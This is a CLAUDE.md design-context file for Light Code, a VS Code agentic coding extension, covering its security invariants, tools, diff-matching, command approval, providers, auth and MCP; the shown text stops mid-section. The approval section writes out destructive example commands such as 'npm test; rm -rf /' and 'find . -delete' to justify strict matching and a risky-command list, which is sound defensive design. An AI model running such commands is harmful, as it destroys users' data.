# CLAUDE.md — Light Code

This file is the durable context for every Claude Code session in this repo. Read it
first. If a decision here conflicts with something you are about to do, this file wins —
raise the conflict with the user rather than working around it.

Keep this file current. When a phase completes or a decision changes, update the relevant
section in the same commit.

---

## 1. What Light Code is

An open-source VS Code extension: a minimal agentic coding assistant. It provides a chat
UI, a small set of built-in agent tools, configurable LLM providers, MCP tool integration,
and image attachments — and deliberately nothing else.

It is built **greenfield**, using the archived [Roo Code](https://github.com/RooCodeInc/Roo-Code)
repository (Apache-2.0, archived 2026-05-15, final release v3.54.0) as a **frozen
reference**. We borrow proven formats and patterns from it. We do not fork it, and we do
not copy code verbatim without attribution. For anything Roo did poorly, check Cline or
Kilo Code, which are actively maintained.

Primary deployment context: **inside an organisation**, against an internal LLM gateway
and internal MCP servers. This drives several design decisions that would otherwise look
over-cautious.

License: MIT. No telemetry, ever.

### Current focus

The **VS Code extension** is the product. A Node-host/browser version is planned later and
is the reason for several architectural constraints below, but no work on it happens until
the extension ships. See §14.

---

## 2. Repository layout

```
packages/core      Agent loop, tools, providers, auth, MCP client, config, secrets.
                   Platform-agnostic. MUST NOT import `vscode`.
packages/ui        React chat + settings UI. Talks over a Transport interface.
                   MUST NOT import VS Code webview APIs directly.
apps/vscode        Thin host: activation, SecretStorage, webview plumbing, ripgrep. ~400 LOC.
apps/host          Node server + browser UI. Published as @chosengeneration/light-code.
                   See §14.
apps/intellij      JetBrains plugin: a panel and a launcher that packs apps/host.
apps/sun           Fire Code: a Windows app (Rust, WebView2) holding many codebases, one
                   Node host per codebase. Published as @chosengeneration/fire-code. §14b.
addons/linux       The Linux add-on (SSH, read-only commands, downloads), its own npm package
                   @chosengeneration/light-code-addon-linux. §12ai.
```

pnpm workspaces. No Turborepo — the repo is too small to justify it.

---

## 3. Hard invariants

These are non-negotiable. The first two are enforced by ESLint; breaking them fails CI.

1. **`packages/core` never imports `vscode`.** Enforced by `no-restricted-imports`.
2. **All outbound network traffic goes through the single `HttpClient` in core.**
   `fetch`, `axios`, `undici`, and `node:http`/`node:https` are banned everywhere else.
   Enforced by `no-restricted-imports`. **One recorded exception (0.150.0):** `http_request` with
   `auth: negotiate` goes through Windows' own HTTP stack, because Kerberos/NTLM needs SSPI, which Node does
   not have - WinHTTP in the Rust helper (`fire-fs` op `negotiate`, `negotiate.rs`) since VS Code 0.270.0;
   it was PowerShell's .NET HttpClient before (§12bw). **Second recorded exception (0.158.0, asked
   for by the user):** the usage dashboard reads the *company directory* (who a login name is) with Windows'
   own LDAP client - the Rust helper's `directory.rs` (wldap32), **never PowerShell since 0.161.0** -
   bound as the signed-in user to this machine's own domain, search only, eight fields, only while usage
   collection is on. **Third recorded exception (0.200.0, chosen by the user after the cost was put to them):** the
   Auditor's and Anti Hallucinator's model calls are made by the Rust helper (`fire-fs watch`, `observer.rs`, reqwest +
   rustls, no proxy), to the chosen profile's base URL only. Auth headers are asked of core's `AuthStrategy` before every
   call and TLS material comes from `resolveConnectionTls`, so neither is reimplemented (§12ap). Nothing else may follow
   any of these out (§12af, §12ag, §12ap).
3. **No default endpoints.** A fresh install contacts nothing. Every URL is user-supplied.
4. **No telemetry, no update checks, no remote assets.** All webview assets are bundled
   locally. CI fails if built output contains an absolute external URL.
5. **These config keys are user-scope only and are ignored if found in workspace config:**
   the entire `profiles` list, `activeProfileId`, `certDir`, `tls`, `python.uvPath`,
   `approvals`, and — from Phase 8b — `vectorStores`, `activeVectorStoreId`, and `embedder`.
   (Not exhaustive any more: `config/scopes.ts` is the list. `project` joined it in 0.120.0 — a
   repository able to name itself could take another team's index prefix.)
   `tls` is the global trust block: a workspace able to add a trusted root, or to switch
   verification off, could intercept the gateway connection leaving nothing the user would
   ever see.
   A hostile repo must not be able to repoint credentials or executables — this means a
   workspace can't inject a whole new profile (its own `baseUrl`/`auth`/`model`) any more
   than it could edit an existing one, and can't switch which profile is active. (Originally
   worded as `provider.baseUrl` + "everything under `auth`" for a single active profile;
   broadened to the whole list once named profiles — §9 — made that shape a list of
   profiles rather than one singleton.)
   **`approvals` was added in Phase 4.** Auto-approve toggles and the "always allow" list
   are *scoped* per workspace (§8) but *stored* user-side, keyed by workspace path.
   Storing them in `.lightcode/config.json` would let any repo you clone pre-approve its
   own shell commands before you had looked at it — a worse hole than the one this
   invariant already closes. **Scope and storage location are separate decisions; do not
   collapse them.**
   **The indexing keys were added when Phase 8b was planned (2026-08-09)**, and they are the
   sharpest case on this list. A workspace able to set `embedder.baseUrl` would exfiltrate
   every file you indexed to an endpoint of its choosing, the moment you opened the repo —
   same threat as repointing a profile, but the payload is your source code. Note the
   contrast with `mcpServers`, which is deliberately *not* here: an MCP server still passes
   through the approval gate on every call, and indexing does not pass through anything.
6. **Cert/key files must live outside the workspace root**, and their resolved paths are on
   a hard deny list for every file-reading tool.
7. **Secrets never cross the bridge toward the UI.** Write-only. No `getSecret` message
   type exists.
8. **Approval UI shows ground truth** — the literal command, the computed diff, the actual
   source — never the model's description of what it intends to do.

### The security boundary, stated precisely

> Light Code makes no network connection the user has not configured. It ships with zero
> default endpoints, no telemetry, no update checks, and no remote assets. The only hosts
> it contacts are the model gateway, MCP servers, and — each only when the user configures and
> switches it on — the vector store and embedding endpoint, S3 buckets, the shared usage store (a folder, bucket or vector store), JupyterHub servers (Fire Code), and Confluence, Jira and Bitbucket sites
> named in config — plus, through `http_request`, hosts the user names in the conversation, each request
> approved. Code that Light Code executes on the user's
> instruction — shell commands, Python tools, MCP servers — is outside this boundary and
> governed by the user's environment.

**Indexing is the largest egress in the product** and the README must say so plainly:
enabling it sends the contents of the workspace to the configured embedding endpoint. It is
opt-in, ships disabled, and confirms the destination on first use (Phase 8b).
**One exception, the user's decision (2026-12-24):** the agent's memory (§12cb) is embedded **automatically once an
embedding model is set** - into the user's OpenSearch connection, else Fire Code's local Qdrant - with a switch to turn
it off. It is short text the user told the agent, not the workspace, and the destination is the user's own store.

We do **not** sandbox executed code, and we do not protect against another process running
as the same user. Say so plainly in the README. Do not overclaim.

Two things sit awkwardly on this line and are treated as *ours* to handle: package-runner
MCP commands (`npx -y ...`) and `uv` resolving PyPI. Both fetch from the internet on
machinery Light Code chose. Warn on the first; make the second use a configured index or
run offline.

---

## 4. Platform interfaces

Everything platform-specific lives behind an interface in core. There is one
implementation of each in v1. That is the point — the second host becomes a port, not a
rewrite.

- `FileSystem` — read, write, stat, list. Plain string paths.
- `Terminal` — run a command, stream output, kill a process tree.
- `SecretStore` — async get/set/delete; reports which backend is active.
- `Config` — load/save/watch scoped JSON config.
- `Transport` — bidirectional message passing between host and UI.
- `HttpClient` — the sole network egress point.

**Paths are plain strings in core.** `vscode.Uri` conversion happens only at the host
boundary. This one leaks more easily than the others; watch for it in review.

---

## 5. Agent loop

Autonomous multi-step, modelled on Roo:

- One tool call per assistant message.
- User approval between steps (subject to auto-approve settings).
- Loop continues until the model calls `attempt_completion`.
- Hard iteration cap (default 25, configurable) with a clear message on hit.
- Tool results are fed back as the next user turn.

---

## 6. Tools

Nine in v1, and more since — see the handover for what exists now:

| Tool | Group | Notes |
|---|---|---|
| `read_file` | read | Line-numbered output; supports offset/limit ranges |
| `list_files` | read | ripgrep-backed; recursive optional; ignores `node_modules`, `.git` |
| `search_files` | read | ripgrep regex with context lines |
| `write_to_file` | edit | Full content. Approval shows a computed diff |
| `apply_diff` | edit | See §7. The primary edit path |
| `execute_command` | command | VS Code integrated terminal with shell integration |
| `use_mcp_tool` | mcp | Namespaced; see §11 |
| `ask_followup_question` | always | Control tool |
| `ask_user_form` | always | Typed input — string, number, boolean, choice, list. See §6b |

**Every tool advertises an optional `why`** (0.43.0), added once in `toToolDefinitions` and
stripped in the loop before validation. The transcript showed a bare tool name and nothing else,
because most models emit no assistant text alongside a call — so the reason had to be part of the
call to be reliably present. Stripping it is what makes it safe to add to an MCP server's own
schema (§11 forbids translating one): the server never sees a property it did not declare, and a
schema shaped in a way `withWhy` does not recognise is left completely alone.
**It moved a measured tradeoff:** `why` is a fixed cost per *advertised* tool, so the dispatcher
now saves prompt at three tools where it used to cost. `agent/dispatch.test.ts` records that
rather than being re-baselined.
| `attempt_completion` | always | Control tool; terminates the loop |

Since then, and worth knowing they exist: `use_skill_file` (§13, a skill's own template
copied into the workspace), `excel_create_workbook` / `excel_save_workbook` / `excel_sheets`
(§12c), `read_debug_session` (§12q, the call stack and variables of a paused debug session —
any language VS Code can debug, via the Debug Adapter Protocol), `confluence_search` /
`confluence_read_page` / `confluence_write_page` and `light_code_export_config` (§12s).

**Explicitly not in v1:** browser automation, semantic/embedding codebase search,
`insert_content`, `list_code_definition_names`, mode-switching and subtask tools, a fetch
tool.

**Semantic search is no longer excluded outright — it moved out of v1 rather than out of
the project.** Reversed by the user on 2026-08-09; two tools (`search_codebase`,
`search_docs`) arrive in Phase 8b, after release. See §12 and §18 for what changed.

Browser automation was raised again in Phase 3 and **stays excluded** — no browser tool,
no bundled browser MCP server. A user who wants it configures a Chrome DevTools MCP server
themselves once Phase 5 lands, which needs nothing from us.
**One narrow exception, decided by the user on 2026-11-21 (§12bd):** `ask_web_chat` drives the user's *own*
Chrome DevTools MCP server to replay one approved request in the organisation's web chat page. Still no bundled
server, and the agent is given none of Chrome's tools - only that one request. Do not widen it into general browsing.

**Two tools arrive after v1**, both added to the plan during Phase 3:
`read_tool_result` (already built — the re-read half of result truncation, §12) and
`notify` (a VS Code toast, needed so unattended scheduled runs can surface results —
Phase 9b).

Constraint: **the model must have read a file in the current session before editing it.**
Cheap invariant, eliminates a class of hallucinated edits.

---

## 6b. Asking the user for input (0.38.0)

`ask_user_form` shows a small form and returns the answers **as a tool result, so the turn
continues**. User-requested, and explicitly not limited to skills — *"agent should be able to
show wherever agent wants to get input from user"*.

- **Why it is not `ask_followup_question`.** That tool ends the turn and treats the next message
  as the answer, which is right for one open question. For four specific values it means the
  assistant describes them in prose, the user answers in prose, and the assistant parses prose
  back into values — three places where a wrong value looks exactly like a right one.
- **Five field types, and no more without a reason.** `string` (optionally multiline), `number`,
  `boolean` (checkbox), `choice` (the existing `Select` — never a native `<select>`, §the UI
  conventions), and `list`: one box split on commas *or* pasted newlines, answered as an array.
  `list` exists because "which trade ids" is a real shape and the alternatives — a string the
  model splits itself, or twenty fields — are both worse.
- **It grants nothing.** A submitted form is input, never permission: acting on what it says
  still goes through the approval gate on its own terms. Reading a filled-in form as consent
  would put model-authored text where ground truth belongs (invariant 8).
- **Coerced host-side as well as in the form.** The UI validates for the person filling it in;
  `coerceFormValue` decides what reaches the model, because a number field must never yield the
  string "twelve" to be discovered somewhere else much later.
- **Absent for a scheduled run**, exactly like `requestPathAccess` — nobody is there to answer,
  and a job that stopped to wait for a form would never finish. The tool says so and continues.
- Every path out of a turn settles a parked form (dismissal, cancel, dispose). A promise nobody
  will resolve is a turn that hangs with nothing to click.

---

## 7. Edit strategy — `apply_diff`

This is the highest-consequence part of the codebase. Read this section fully before
touching it.

### Format

Roo's marker format, which models are heavily trained on:

```
<<<<<<< SEARCH
:start_line:42
-------
  throw new Error("no user")
=======
  throw new UnauthorizedError("no user")
>>>>>>> REPLACE
```

- Multiple blocks per call, for one file.
- `:start_line:` is a **hint** used to prioritise search order, not a requirement.
- **All blocks are validated before any write.** Partial application is forbidden.
- Reject `:start_line:` or other markers appearing after the `=======` separator — this is
  a real failure mode observed in Roo with some models.

### Matching cascade — deterministic, in order

1. **Exact match** after normalising line endings to `\n`.
2. **Whitespace-insensitive**: compare with leading/trailing whitespace stripped per line;
   apply using the file's real indentation.
3. **Anchor match** (blocks of 5+ lines only): match first and last lines, verify the
   interior is consistent.
4. **Fail** — return the failure plus the actual current text around the hinted region so
   the model can retry with correct context.

**There is no similarity threshold and no Levenshtein scoring.** This is a deliberate
divergence from Roo, whose fuzzy matcher produced both false rejections (99% similar,
needed 100%) and the risk of silent misapplication. A rejected edit costs a retry; a
misapplied edit costs data.

**Do not add fuzzy matching later without an explicit decision from the user.**

### Other rules

- **Uniqueness required.** If SEARCH text matches in more than one place, reject and ask
  for more context. Never "apply to the first occurrence."
- **Line endings:** detect the file's dominant EOL on read, normalise to `\n` for all
  model-facing content, restore the original on write. Without this, every edit to a CRLF
  file fails. This is not optional on Windows.
- **Normalisation is limited to line endings and trailing whitespace.** Do not decode HTML
  entities or apply any other transformation to the SEARCH block — Roo had a bug here.
- **Consecutive-mistake tracking** per file: after N failed attempts on the same file
  (default 3), stop and surface it rather than letting the model loop.

---

## 8. Approval, checkpoints, modes

### Approval

- Per-invocation by default. **All auto-approve toggles ship off.**
- Granular auto-approve by category: read / edit / command / mcp.
- **Command "always allow" is exact-match only, on every platform.** A command is
  auto-approved only when its string is byte-for-byte identical to one previously
  approved in this workspace. `npm test` covers exactly `npm test` and nothing else —
  `npm test; rm -rf /` is a different string and still prompts.
  *(Revised during Phase 3. This was originally "no command allowlist on Windows",
  because deciding whether a command is covered by a pattern means tokenising
  PowerShell's grammar — `;`, `&&`, `|`, `$(...)`, nested quoting — and a parsing bug
  silently auto-approves a chained destructive command. Exact matching needs no parser
  at all, so the hazard disappears and the platform carve-out with it. **Do not
  "improve" this into prefix or glob matching** — that reintroduces exactly the problem
  this avoids.)*
- "Always allow" scopes to a specific tool in a specific workspace. Never global.
- Approval UI renders ground truth (invariant 8).

- **Risky commands always ask, and there is a built-in list** (0.102.0, requested for Auto mode).
  `approval/riskyCommands.ts`. Checked before the allowlist, before the category toggle, and
  before `approvals` is read at all - so it works in a workspace with nothing configured. Same
  precedence section 11 gives MCP tools: **never beats always**, so a stale "always allow" cannot
  resurrect a command the user has since marked risky.
  **Patterns are permitted here although section 8 forbids them in the allowlist**, and the
  asymmetry is the whole justification: a wrong *allow* rule fails open and runs something
  dangerous unapproved, while a wrong *risky* rule fails closed - an extra prompt, or no match and
  the command sits in front of the ordinary prompt anyway. Substrings rather than regular
  expressions, which is `mcp/deny.ts`'s call for `mcp/deny.ts`'s reason: a regex typed into a
  settings box fails open when it is subtly wrong and nothing says so.
  **The built-in list is on unless `commands.builtinRisky` is false**, because a protection that
  has to be configured first arrives after the first accident. It is deliberately short: an entry
  that fires on everyday work gets the feature switched off, so a false positive costs more than a
  gap. Two drafts proved that - `format ` caught `npm run format`, and the matcher's own `trim()`
  destroyed the significant trailing space in `checkout -- ` so it caught `checkout --track`. Both
  were found by the "leaves ordinary work alone" test, which is the half of that file worth
  keeping.
  `commands` is **user-scope only** (invariant 5) for `approvals`' reason pointing the other way:
  a repository able to write here would pre-*disarm* the check rather than pre-approve, and the
  first anybody would know is a command that never stopped. It **is** exportable, unlike
  `approvals`, because importing somebody's rules can only add prompts.

- **Auto mode runs read-only and compile-only commands unprompted** (0.103.0, reported from real
  use: compiling a Python file still asked, which in a mode where nearly all the work is commands
  is the mode being unusable rather than careful). `approval/safeCommands.ts`.
  **The naive version is exactly what section 8 forbids**: a safe-prefix allowlist auto-approves
  `grep foo && rm -rf /`, which begins with a harmless prefix, and section 8 refuses prefix
  matching because deciding what a pattern covers means tokenising the shell.
  That objection is answered **not by parsing better but by refusing to look at anything that
  could chain**: a command qualifies only when it contains no shell metacharacter at all - no
  `;`, `&`, `|`, redirect, substitution, backtick or newline. There is no grammar to get wrong,
  only a character test, and anything uncertain falls through to the prompt. A quoted `;` is
  refused too, which is the conservative direction and the one this can afford.
  Two absences are the load-bearing part of the list: **`find`**, because `find . -delete` needs
  no metacharacter and the risk is the program's own flags rather than the program; and
  **`python foo.py`**, because running a script is running whatever is in it - `python -m
  py_compile` is in because compiling is not executing, and `python -c` is out because it is.
  Scoped to the mode via `Mode.autoApproveSafeCommands`, checked **after** the risky list so
  safety can skip a prompt and never silence one, and read per request so switching out of Auto
  takes the relaxation with it in the same turn.
- **The list was written in Unix program names, on a product whose primary platform is Windows**
  (0.104.0, reported: compiling Python still asked in Auto mode). `python -m py_compile` was on it;
  `py -m py_compile`, `python.exe`, `.venv\\Scripts\\python.exe` and an absolute interpreter path were
  not - and the last is what this product's own Python tooling uses. **Every miss is a prompt, and
  enough of them is the mode being unusable rather than careful**, which is the failure the mode
  exists to fix arriving through its own list. `compileall` was missing for the same kind of
  reason: `py_compile` takes one file, and people compile projects.
  Two normalisations answer it, both applied to the *already unchainable* command so no grammar is
  involved. `normaliseProgram` reduces the leading token to a bare name, which concedes that the
  list vouches for a program *name* rather than a binary - already true of anything resolved
  through `PATH`. `stripInertPythonFlags` skips interpreter options so the **action** is where a
  prefix can see it. **Order is load-bearing: the chain check runs on the original**, because
  normalising removes the directory and would take a `&` hiding in a path with it.
  **`-X` is not dangerous and the reasoning is worth keeping**, because it was asked directly. It
  cannot name code to run - measured, `python -X totally_made_up_key --version` prints the version,
  since unknown keys are data in `sys._xoptions`. What decides is `-c`, `-m` or a filename, so
  skipping flags never turns running into compiling and `python -X dev app.py` still asks. **Never
  add a flag to that list without that property**, and `-m` in particular stays off it: `-m
  py_compile` is a phrase somebody vouched for, `-m` alone is not.
- **The attach button was disabled mid-turn** (0.103.0, reported as "the attachment doesn't seem
  to be queued, only message is passed on"). Everything downstream was right - the composer sends
  images, the host queues them, the loop consumes them - and the button was left over from when a
  message sent during a turn was refused outright. Paste and drop were never disabled, so it was
  the one way in that still silently said no, and from the outside that is indistinguishable from
  the attachment being dropped. `ComposerAttach.test.tsx` is a render test because the defect was
  a single prop, invisible to every test of the behaviour it prevented.

### Checkpoints

Shadow-git snapshot before the first edit of a task, allowing rollback. Borrowed from Roo.
A mode that does its editing through the shell (`Mode.commandsEdit`, §12i) snapshots before its
first *command* instead — otherwise the Rollback button is present and covers nothing.
Cheap insurance, and it pairs well with the strict-matching decision.

### Modes and tool groups

Tools belong to groups (`read`, `edit`, `command`, `mcp`, `always`). A mode includes or
excludes groups.

- **Auto** — all groups, and **the default**. Shell-first working; see §12i, including why it is the one
  mode whose commands take a checkpoint.
- **Ask** — `read`, `mcp`, `always`. This *is* the read-only mode; it is not a separate flag.
- **Agent team** — all groups, with specialists consulted (and a Strategy, §12ar).
- **Code was removed** (VS Code 0.201.0, asked for by the user). A saved `code` resolves to Auto, which has the
  same groups (`RENAMED` in `modes/builtin.ts`, beside `junior`); `CODE_MODE` survives only as the loop's
  internal full-access default for headless runs and tests, never offered.

This mechanism doubles as the tool-profile system for context budgeting (§12). Custom
user-defined modes are deferred.

---

## 9. Providers

Three wire adapters, one interface:

- **OpenAI-compatible** — DeepSeek is a preset over this (base URL + label).
- **Anthropic Messages** — built in Phase 7.
- **Gemini `generateContent`** — built in Phase 7.
- **`vscode-lm` — GitHub Copilot from VS Code** (0.162.0), which is not a wire of ours at all; see below.

### GitHub Copilot through VS Code (0.162.0)

Asked for: "if it is already configured in VS Code, user should be able to re-use it easily for light
code or fire code". `providers/hostModels.ts` holds the reasoning; the shape:

- **VS Code's Language Model API, never Copilot's token.** `vscode.lm` makes the request with Copilot's
  own sign-in after a one-time consent prompt; Light Code sees no token and opens no connection, so
  invariants 2 and 3 are untouched (the egress is VS Code's). Reading Copilot's GitHub token and calling
  GitHub's Copilot servers directly was **refused**: unofficial, against GitHub's terms for other clients,
  and the shape of thing a managed machine alerts on. Do not add it.
- **One interface, plain JSON.** `HostLanguageModels` (`listModels`, `chat` yielding `StreamChunk`s) over
  our own `ChatMessage`s; `HostServices.languageModels` supplies it and `createChatProvider` takes it as a
  last argument. Model lists, the reported window (Copilot's `maxInputTokens`) and Test Connection route
  through `listModelsFor`/`testHostModels` in the bridge. The profile stores `baseUrl:
  vscode://language-models`, a label the schema accepts and nothing ever fetches.
- **VS Code side** (`apps/vscode/src/platform/languageModels.ts`): the API is declared locally and found
  at run time - **the 1.84 floor is not raised for it**; without tool calling (about 1.95) the preset is
  simply not offered. No system role exists, so the system prompt is the first user message,
  byte-identical every turn; neighbours of one role are merged. Tool schemas go through
  `toPortableParameters` (Gemini's strict pruning), because the model behind Copilot is the user's choice.
- **Fire Code, the Node host and JetBrains reach it through a relay** (`platform/node/lmRelay.ts`, the
  user's choice over "VS Code only"), so it works only while a VS Code window with the extension is
  open, and says exactly that otherwise. Every window serves a random pipe and writes `{pipe, token}` to
  `%LOCALAPPDATA%\light-code\lm-relay\<pid>.json`; a request without that token gets nothing, compared in
  constant time - so another Windows user cannot use it whatever the pipe's ACL. Same-user processes can,
  as with everything here (§3). A dead window's file is removed when a client fails to connect. Not on
  `--server`: one person's Copilot would answer every user.
- The preset is offered only where `hostCapabilities().hostModels` is true; the form then hides the URL,
  key, auth and thinking fields, and fetches the model list at once. `lmRelay.test.ts` drives the real pipe.
- **Not verified against a live Copilot** - the conversion is tested against fake part classes and the
  relay against a fake model; the consent prompt and real tool calling are the first things to check.

`providers/factory.ts` picks the adapter from `profile.wireFormat`. Because auth is a
separate axis, that is a one-line switch and mutual TLS composes with Anthropic exactly as
it does with OpenAI. **An API key's header name is wire-format-specific** (`x-api-key`,
`x-goog-api-key`, `Authorization: Bearer`) and is derived from the profile — getting it
wrong is a 401 that reads as a bad key.

Presets prefill base URL and wire format. **Every field remains user-editable.** No
hardcoded endpoints anywhere (invariant 3).

**Named profiles.** Users have several — e.g. the corporate gateway and a local dev model —
switchable without retyping. Borrowed from Roo's API configuration profiles.

### Model selection

Dropdown populated from the provider's models endpoint (`/v1/models`, `/v1beta/models`),
with **free-text entry always available** and a manual refresh. Gateways frequently return
their own catalogue or 404 — never make the dropdown a hard dependency.

Ship a local metadata table keyed by model ID for **context window, vision support, and
tool-use support**, since models endpoints do not reliably report these. Per-profile
overrides in the UI. Unknown IDs (likely with gateway aliases) default conservatively.

---

## 10. Auth

Auth is a **separate pluggable axis from wire format**, so any strategy composes with any
adapter.

```
Provider = { wireFormat, baseUrl, auth, model, headers? }
Auth     = { type: "apiKey" | "apigeeMtls" | "none", ... }
```

### Simple config (UI default)

Preset, base URL, API key, model.

### Advanced config — `apigeeMtls`

**Replaces** the API key rather than supplementing it. Never both live at once.

Flow: mTLS handshake to the token endpoint → `client_credentials` grant → `access_token`
+ `expires_in` → attached to inference requests.

Implementation requirements:

- **Proactive refresh:** refresh at `issuedAt + expiresIn - skew` (default 60s). Never wait
  for a 401 — it stalls mid-stream.
- **Single-flight:** concurrent requests share one in-flight refresh promise.
- **One 401 retry:** force-refresh, retry once, then a clear error. Never loop.
- **Streaming:** validate token lifetime before opening a stream, with margin for a long
  generation.
- **Token in memory only.** Never on disk, never in logs, redacted in the audit log.

All of these are configurable in Advanced with working defaults:
`tokenUrl` (default: baseUrl origin + `/oauth/token`), `grantType`, `clientId`,
`clientSecretRef`, `scope`, `extraTokenParams`, `tokenHeaderName` (default
`Authorization`), `tokenHeaderPrefix` (default `Bearer `), `tokenPath`, `expiresInPath`,
`fallbackExpirySeconds` (default 3600 — some gateways omit expiry entirely),
`refreshSkewSeconds`, `extraHeaders`.

### Connection trust vs. client identity — keep these separate

A **client certificate** is how the gateway identifies you. **Connection trust** is how you
decide the gateway is who it claims to be. Until 0.1.2 they were tangled: a CA could only be
supplied inside the `apigeeMtls` auth block, so an ordinary API-key user behind a
TLS-intercepting corporate proxy had **no way to add their root CA at all** and was simply
blocked. `ProviderProfile.tls` now carries `caFile` and `rejectUnauthorized` for every auth
type, and it merges with any client material the auth strategy supplies.

`rejectUnauthorized: false` exists, per-profile and off by default. It is a genuine hole —
an interceptor can read and modify the traffic including the API key, undetectably — and
the UI says so in those terms whenever it is on. It is here because "my gateway uses an
internal CA I cannot easily export" is a real, common situation that otherwise blocks the
product entirely, and someone in that position will find a worse workaround. **The CA path
is the fix; this is the escape hatch.** Note it needs no invariant-5 entry of its own: the
whole `profiles` list is already user-scope only, so a workspace cannot switch verification
off.

### Certificates

User specifies a **directory** plus filenames; filenames resolve against it, absolute paths
override it. Defaults `client.crt` / `client.key`. Support `pfx` as an alternative — corporate
Windows PKI usually issues `.pfx`. Passphrase is a `SecretStorage` ref, never a literal.

**Configured once, globally.** The top-level `tls` block (CA, client certificate, key, PFX,
passphrase ref, `rejectUnauthorized`) applies to every connection — gateway, token endpoint,
OpenSearch, embedder. Per-connection settings layer over it through the one resolver in
`platform/connectionTls.ts`; see §19 for the three merge rules and why each is what it is.
**Do not add a fifth place to configure a CA** — go through that resolver.

- Validate **at config time**: files exist, parse, key matches cert, and report `notAfter`.
- Warn at 30 and 7 days before expiry.
- Watch cert files; on change rebuild the TLS agent and drop the cached token.
- Handshake errors must name the file and the reason (expired / key mismatch / CA
  untrusted). Never surface raw OpenSSL codes.
- `certDir` must be outside the workspace and on the tool deny list (invariants 5, 6).
- Support `NODE_EXTRA_CA_CERTS` and a configurable `ca` path — corporate TLS interception
  will otherwise break the one legitimate connection.

### Test Connection

A button in Advanced that runs load-certs → get-token → list-models and reports **which
step failed**. This is the highest-value piece of UI in the settings panel; it converts a
class of opaque TLS and OAuth failures into a one-click diagnosis.

---

## 11. MCP

Client runs **host-side** (extension host; later the Node main process) — it spawns
processes and opens sockets, so it can never run in the webview.

- SDK: `@modelcontextprotocol/sdk`. Do not hand-roll JSON-RPC.
- Transports: **stdio** (common case) and **Streamable HTTP**. Check current SDK/spec
  status before implementing — this area moves quickly. SSE is superseded but still
  deployed in the wild.

**SDK notes, verified against 1.30.0 in Phase 5** (re-verify on upgrade — this section
was already stale once):
- Transports live at `@modelcontextprotocol/sdk/client/stdio.js` and
  `.../client/streamableHttp.js`; the `Client` class at `.../client/index.js`.
- `tools/list_changed` no longer needs a hand-registered notification handler —
  `ClientOptions.listChanged.tools.onChanged` covers it.
- `jsonSchemaValidator` is configurable (`./validation/ajv`, `./validation/cfworker`) but
  optional; Ajv is the default and is what we use.
- **`StdioServerParameters.env` replaces the default rather than merging.** The SDK's
  `getDefaultEnvironment()` is already a safe allowlist (`PATH`, `HOME`, … — no blanket
  inheritance), which is exactly what §15 wants. But passing any `env` at all drops it,
  so a server given one variable would lose `PATH` and fail to spawn. Always spread:
  `{ ...getDefaultEnvironment(), ...configured }`.
- The SDK's concrete transports are **not assignable to its own `Transport` interface**
  under `exactOptionalPropertyTypes` (`sessionId: string | undefined` vs `sessionId?:
  string`). One narrow cast in `mcp/client.ts` handles it; drop the cast if upstream fixes it.
- Config uses the standard `mcpServers` shape so users can paste configs from other
  clients unchanged.
- Global and workspace scopes; workspace wins.
- **Namespace every tool** (`filesystem__read_file`). Collisions across servers are
  inevitable.
- Per-server and per-tool enable toggles **from the start** — a single server can expose
  forty tools and they all land in the system prompt.
- **Connect when the Light Code panel opens** — health status in the UI; restart on
  crash; handle `tools/list_changed`.
  *(Revised in Phase 5. This said "lazy connect on first use", which was applied too
  literally: a server sat at `idle`, and a mistyped command was indistinguishable from a
  working one until something happened to use it. The constraint that actually matters is
  not spawning processes at VS Code startup — and the extension activates on
  `onView:lightCode.chatView`, so panel-open is already well after startup and is a clear
  signal of intent. Note this means an `npx`-based server fetches from the network when
  the panel opens; that is why the §3 package-runner warning is shown in the MCP tab.
  Startup is fire-and-forget so a slow server never delays the panel rendering.)*
- Secrets interpolated from `SecretStorage`/env, never written into the config file.
  `${env:NAME}` was not actually resolved until 0.124.0 — it went out literally, which a server
  answers with a 401 that reads as a bad token. Unknown `${kind:…}` forms (VS Code's `${input:}`)
  are refused rather than sent. **A plain token in a header was verified reaching the server on a
  real socket** (`mcp/httpHeaders.test.ts`), both transports — check that test before suspecting
  the header path again. When Automatic falls back to SSE and both fail, **both** errors are
  reported: the second used to replace the first, so a Streamable failure followed by a 401 on the
  SSE GET looked like a rejected token. The form now offers Transport for that reason. And the
  global tool timeout was handed to the registry and never forwarded to a connection, so MCP calls
  were still cut at the SDK's 60s.
- **Schema translation per provider** is a common source of silent tool-call failures.
  MCP gives JSON Schema; Anthropic wants `input_schema`, OpenAI nests under
  `function.parameters`, and providers differ on tolerated keywords.

**Deferred:** resources, prompts, and **sampling** (a real security surface — do not
implement without an explicit decision).

---

## 12. Context management

Three things compete for the window, and they scale very differently. Results dominate.

- **Prompt caching inverts the obvious answer.** Tool definitions sit at the front of the
  prompt. Swapping them per turn to "save context" invalidates the cache prefix *and all
  history after it*, costing more than sending everything. **The static prefix must be
  stable within a session.** Selection happens at mode/session boundaries only.
- **Result truncation with a re-read handle** — the single biggest lever, and the one thing
  that must exist in v1 because retrofitting changes every tool's return path. Cap results
  (~2k tokens), store full output on disk, return a reference the model can re-read with an
  offset.
- **Drop superseded results** — if a file was read three times, only the latest matters.
- **History compaction** past a threshold: summarise oldest turns, keep the last N verbatim.
  Never compact mid-tool-call. Preserve file paths, commands run, and decisions made.
- **Modes are the tool-profile mechanism** (§8). Do not build a separate one.
- **Instrument it:** per-request token breakdown (system / tool defs / history / results)
  plus cache hit rate, surfaced in the UI.

Semantic retrieval over tool descriptions is **out** — silent misses, embedding dependency,
and turn-1 queries don't predict step-7 needs.

**Revised 2026-08-09.** The user asked for skill and tool documentation to be retrievable
from a vector store, which reverses the paragraph above. The reasoning behind it was never
"retrieval is useless" — it was that **tool definitions sit at the front of the prompt, so
varying them per turn invalidates the cache prefix and everything after it.** That cost is
real and unchanged, so Phase 8b resolves it structurally rather than by accepting it:

- Retrieval is exposed as **tools the model calls** (`search_docs`, `search_codebase`).
  Results arrive as tool results, mid-conversation, where they cost nothing at the prefix.
- The set of *available* tools stays byte-stable for a whole session. Using retrieval to
  choose **which** tools load is permitted only at a mode or session boundary — the
  carve-out this section already made.

**Do not turn this into per-turn tool-definition selection.** That is the specific thing
the original decision ruled out, and the reason still holds.

### The dispatcher (2026-08-14) — and why it is *not* the thing this section forbids

The user asked for tool and skill documentation to live in a vector store, retrieved
semantically, loaded into context on demand and dropped again afterwards. Read quickly that
sounds like exactly the banned design. It is not, and the distinction is worth writing down
precisely, because the next session will have the same doubt.

What §12 forbids is **the set of advertised tool definitions varying per turn**: they sit at
the front of the prompt, so changing them invalidates the prefix and all history after it.
What shipped instead:

